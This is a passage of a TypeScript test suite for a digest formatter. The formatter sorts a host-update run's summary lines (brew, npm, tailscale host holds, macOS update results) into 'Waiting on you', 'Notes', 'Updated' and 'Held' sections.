    expect(section(text, "Waiting on you")).toBe("- tailscale: cannot read host-a (login-failed), so this host and every later one hold it; fix the login or the connection (docs/tailscale-upgrades.md)");
    expect(section(text, "Notes")).toContain("- tailscale: host-b did not answer (timeout) and is asked again at the next run; this host and every later one hold it (docs/tailscale-upgrades.md)");
    expect(text).not.toContain("unrecognized");
  });
  test.each([
    ["timeout", true],
    ["unreachable", true],
    ["login-failed", false],
    ["host-key", false],
  ] as [string, boolean][])("an earlier host that cannot be read for %p is %p a note, not an ask (OUP-838)", (why, asleep) => {
    // Fails on: the cannot-read branch of digest.ts: every reason, a Mac that is asleep or off included, stood under Waiting on you with fix the login or the connection.
    const hold = `tailscale: cannot read host-a (${why}) (later hosts wait, see docs/tailscale-upgrades.md)`;
    const text = digest(`=== studio summary ===\n  brew: upgraded: other; release check: other waits: before says not now, ${hold}\n`);
    expect(text).not.toContain("unrecognized");
    if (asleep) {
      expect(section(text, "Waiting on you")).toBe("Nothing waits on you.");
      expect(section(text, "Notes")).toContain("- tailscale: host-a did not answer (" + why + ") and is asked again at the next run; this host and every later one hold it (docs/tailscale-upgrades.md)");
    } else {
      expect(section(text, "Waiting on you")).toBe(`- tailscale: cannot read host-a (${why}), so this host and every later one hold it; fix the login or the connection (docs/tailscale-upgrades.md)`);
    }
  });
  const cannotText = (items: string) => digest(`=== studio summary ===\n  brew: upgraded: other; release check: other waits: before says not now, tailscale: cannot read ${items} (later hosts wait, see docs/tailscale-upgrades.md)\n`);
  test("a login or host key that failed past 200 characters of hosts still asks, and every host that asks is named (OUP-838)", () => {
    // Fails on: the digest parsing the host list after one() cut it at 200 characters: an asking host past the cut dropped out and nothing waited on you.
    const quiet = Array.from({ length: 8 }, (_, i) => `host-${i + 1} (unreachable)`).join(" and ");
    const text = cannotText(`${quiet} and host-9 (login-failed)`);
    expect(section(text, "Waiting on you")).toBe("- tailscale: cannot read host-9 (login-failed), so this host and every later one hold it; fix the login or the connection (docs/tailscale-upgrades.md)");
    expect(section(text, "Notes")).toContain("- tailscale: host-8 did not answer (unreachable)");
    const long = cannotText(["alpha.example.test", "bravo.example.test", "charlie.example.test", "delta.example.test"].map((h, i) => `${h.repeat(2)} (${i === 3 ? "host-key" : "unreachable"})`).join(" and "));
    expect(section(long, "Waiting on you")).toContain("delta.example.testdelta.example.test (host-key)");
  });
  test("a missing reason and a reason word no reader of ours writes still ask: only timeout and unreachable are quiet (OUP-838)", () => {
    // Fails on: the quiet filter treating every reason but the two exact words as a note: a reader that could not start ssh, or a custom reader's own word, went quiet.
    expect(section(cannotText("host-a (no answer)"), "Waiting on you")).toBe("- tailscale: cannot read host-a (no answer), so this host and every later one hold it; fix the login or the connection (docs/tailscale-upgrades.md)");
    expect(section(cannotText("host-a (auth-denied)"), "Waiting on you")).toBe("- tailscale: cannot read host-a (auth-denied), so this host and every later one hold it; fix the login or the connection (docs/tailscale-upgrades.md)");
    expect(section(cannotText("host-a (auth-denied)"), "Notes")).not.toContain("did not answer");
  });
  test("one host that did not answer and one that cannot be logged in to: the first is a note, the second still asks (OUP-838)", () => {
    // Fails on: the same branch: both stood under Waiting on you.
    const text = digest("=== studio summary ===\n  brew: upgraded: other; release check: other waits: before says not now, tailscale: cannot read host-a (timeout) and host-b (host-key) (later hosts wait, see docs/tailscale-upgrades.md)\n");
    expect(section(text, "Waiting on you")).toBe("- tailscale: cannot read host-b (host-key), so this host and every later one hold it; fix the login or the connection (docs/tailscale-upgrades.md)");
    expect(section(text, "Notes")).toContain("- tailscale: host-a did not answer (timeout) and is asked again at the next run; this host and every later one hold it (docs/tailscale-upgrades.md)");
  });
  test("a host WITHOUT the root-copy key whose turn is held waits on you, also when another package upgraded in the same run (OUP-711)", () => {
    // Fails on: no digest pattern for the hold of this host's turn: the one-fragment note was filed under Notes, and every later host waited with nothing under "Waiting on you".
    const hold = "tailscale held at this host's turn: system/sh.brew.tailscale is not running (later hosts wait, see docs/tailscale-upgrades.md)";
    for (const core of ["upgraded: other", "nothing to update"]) {
      const text = digest(`=== studio summary ===\n  brew: ${core}; release check: ${hold}\n`);
      expect(section(text, "Waiting on you")).toBe("- tailscale: held at this host's turn, every later host waits (system/sh.brew.tailscale is not running); the way out is in docs/tailscale-upgrades.md");
      expect(text).not.toContain("unrecognized");
    }
  });
});

describe("the pinned tailscale daemon part", () => {
  const line = (part: string) => `=== studio summary ===\n  brew: upgraded: tailscale; ${part}\n`;
  test("a pin behind the keg waits on you, named with both versions", () => {
    // Fails on: the digest entry for "keg moved, daemon on pinned copy" (src/host/digest.ts): without it the part is unrecognized.
    const text = digest(line("keg moved, daemon on pinned copy 1.2.3 BEHIND the keg 1.4.0"));
    expect(section(text, "Waiting on you")).toBe("- tailscale: the daemon runs a pinned copy 1.2.3, behind the keg 1.4.0; move the pin");
    expect(text).not.toContain("unrecognized");
  });
  test("a pin that is not behind is a note, not a wait", () => {
    const text = digest(line("keg moved, daemon on pinned copy 1.4.0"));
    expect(section(text, "Waiting on you")).toBe("Nothing waits on you.");
    expect(text).toContain("tailscale: the keg moved, the daemon runs a pinned copy 1.4.0");
    expect(text).not.toContain("unrecognized");
  });
  test("a version that was not read waits on you", () => {
    const text = digest(line("keg moved, daemon on pinned copy (version not read)"));
    expect(section(text, "Waiting on you")).toBe("- tailscale: the daemon runs a pinned copy whose version was not read; check it");
  });
});

describe("the stuck tail is read in the brew lane only (OUP-642)", () => {
  test("a reviewer reason in the npm lane that ends like a stuck tail is no stale-keg line", () => {
    // Fails on: readLine (digest.ts), which read the " [<pkg>(N runs, since D) ]" tail in every lane.
    const text = digest("=== studio summary ===\n  npm: FLAGGED — FLAG [fake(3 runs, since yesterday) ]\n");
    expect(text).not.toContain("still on a deleted keg");
    expect(section(text, "Held")).toContain("fake(3 runs, since yesterday)");
  });
});

// The OS-update step's lines (apply/run.ts adds them after the summary block: a header, the step's own log lines, and `  os: <result>`).
describe("the OS update step in the digest", () => {
  const os = (...lines: string[]) => digest(`${QUIET}\n--- os update ---\n${lines.join("\n")}\n`);
  test("a run with nothing pending says nothing about it: neither the header nor the result line is unrecognized", () => {
    // Fails on: readRunBlock (prev-log.ts) having no place for `--- os update ---` and `  os: ...`: both went to `other` and were shown as unrecognized lines under Waiting on you.
    const d = os("  os: none pending");
    expect(d).not.toContain("unrecognized");
    expect(section(d, "Waiting on you")).toBe("Nothing waits on you.");
    expect(d).not.toContain("## Notes");
  });
  test("a result that needs a person waits on you, in the step's own words", () => {
    const d = os("  os: macOS 15.2 pending, no authrestart user configured (osUpdate.authrestartUser)");
    expect(d).not.toContain("unrecognized");
    expect(section(d, "Waiting on you")).toBe("- os update: macOS 15.2 pending, no authrestart user configured (osUpdate.authrestartUser)");
  });
  test("a failed step waits on you too", () => {
    const d = os("  os update: softwareupdate -l exited 1", "  os: could not list updates (rc 1)");
    expect(section(d, "Waiting on you")).toBe("- os update: could not list updates (rc 1)");
    expect(section(d, "Notes")).toBe("- os update: softwareupdate -l exited 1");
  });
  test("an install that took is an update, with its version", () => {
    const d = os("  os: macOS 15.2 installed (15.2, build 24C101)");
    expect(d).not.toContain("unrecognized");
    expect(section(d, "Updated")).toBe("- os update: macOS 15.2 installed (15.2, build 24C101)");
    expect(section(d, "Waiting on you")).toBe("Nothing waits on you.");
  });
  test("an install that did not apply, or lost services, is not an update", () => {
    const d = os("  os: macOS 15.2 not applied: the host reads 15.1 (build 24B83), expected 15.2");
    expect(section(d, "Updated")).toBe("Nothing updated.");
    expect(section(d, "Waiting on you")).toContain("os update: macOS 15.2 not applied");
  });
  test("the step's warnings wait on you and its other lines are notes", () => {
    const d = os("  os update: macOS 15.2 drained for reasons", "  os update: WARNING undrain m1 exited 1", "  os: none pending");
    expect(section(d, "Waiting on you")).toBe("- os update: WARNING undrain m1 exited 1");
    expect(section(d, "Notes")).toBe("- os update: macOS 15.2 drained for reasons");
  });
  test("a stray line in the block is still shown as unrecognized", () => {
    expect(os("  os: none pending", "something else")).toContain("unrecognized: something else");
  });
});

// What an earlier run left is the step's first line (`  os update: earlier result: <result>`); this run's own `  os:` line may say something else.
describe("the OS update step: an earlier run's result is judged like a result", () => {
  const os = (...lines: string[]) => digest(`${QUIET}\n--- os update ---\n${lines.join("\n")}\n`);
  test("a failed update stays in Waiting on you when this run's own line is another pending update", () => {
    // Fails on: the earlier result being filed under Notes whenever this run's `os:` line was not "none pending".
    const d = os("  os update: earlier result: macOS 27.1 not applied: the host reads 27.2 (build 24Z1), expected 27.1", "  os: macOS 27.3 pending, its go-ahead (g-1) was already used for it: a new go-ahead is needed to try again; nothing drained");
    expect(section(d, "Waiting on you")).toBe(
      "- os update: macOS 27.1 not applied: the host reads 27.2 (build 24Z1), expected 27.1\n- os update: macOS 27.3 pending, its go-ahead (g-1) was already used for it: a new go-ahead is needed to try again; nothing drained",
    );
    expect(d).not.toContain("## Notes");
  });
  test.each([
    ["services missing after the restart", "macOS 27.1 installed (27.1), services missing after the restart: a.b"],
    ["restart did not happen", "macOS 27.1: restart did not happen (the host has not restarted since the install); the update is installed, the restart is owed: restart the host"],
    ["restart owed", "macOS 27.1 installed, restart owed: restart the host (an authenticated restart may still be armed)"],
    ["install did not apply", "macOS 27.1: install did not apply (the host has not restarted and still reads 27.0); an authenticated restart may still be armed"],
  ])("an earlier result '%s' waits on you beside a new pending update", (_n, prior) => {
    const d = os(`  os update: earlier result: ${prior}`, "  os: macOS 27.3 pending, host busy: not installed");
    expect(section(d, "Waiting on you")).toContain(`- os update: ${prior}`);
    expect(section(d, "Updated")).toBe("Nothing updated.");
    expect(d).not.toContain("## Notes");
  });
  test("an earlier install that took is under Updated although a newer update is listed", () => {
    const d = os("  os update: earlier result: macOS 27.1 installed (27.1, build 24Z1)", "  os: macOS 27.3 pending, host busy: not installed");
    expect(section(d, "Updated")).toBe("- os update: macOS 27.1 installed (27.1, build 24Z1)");
  });
  test("the same result in both lines is said once", () => {
    const line = "macOS 27.1 not applied: the host reads 27.2, expected 27.1";
    const d = os(`  os update: earlier result: ${line}`, `  os: ${line}`);
    expect(section(d, "Waiting on you")).toBe(`- os update: ${line}`);
  });
  test("an install that was not started because of a stop is not an update", () => {
    // Fails on: the success pattern matching "not installed (...)" as " installed (".
    const d = os("  os: macOS 27.3 not installed (a stop came before the install call)");
    expect(section(d, "Updated")).toBe("Nothing updated.");
    expect(section(d, "Waiting on you")).toBe("- os update: macOS 27.3 not installed (a stop came before the install call)");
  });
  test("the step's other log lines are still notes", () => {
    const d = os("  os update: macOS 27.3 drained for reasons", "  os: none pending");
    expect(section(d, "Notes")).toBe("- os update: macOS 27.3 drained for reasons");
  });
});

describe("a one-package hold (OUP-907)", () => {
  test("names the held package, never the whole batch", () => {
    const text = digest("=== studio summary ===\n  brew: nothing to update\n  npm:  upgraded: cli; FLAGGED — held plain: install script runs unreviewed package files: plain@1.1.0 postinstall: node p.js\n");
    expect(section(text, "Held")).toContain("npm plain: install script runs unreviewed package files");
    expect(text).not.toContain("whole batch");
    expect(section(text, "Waiting on you")).toContain("npm plain: read the reason, then update it by hand or wait for a newer release");
  });
});
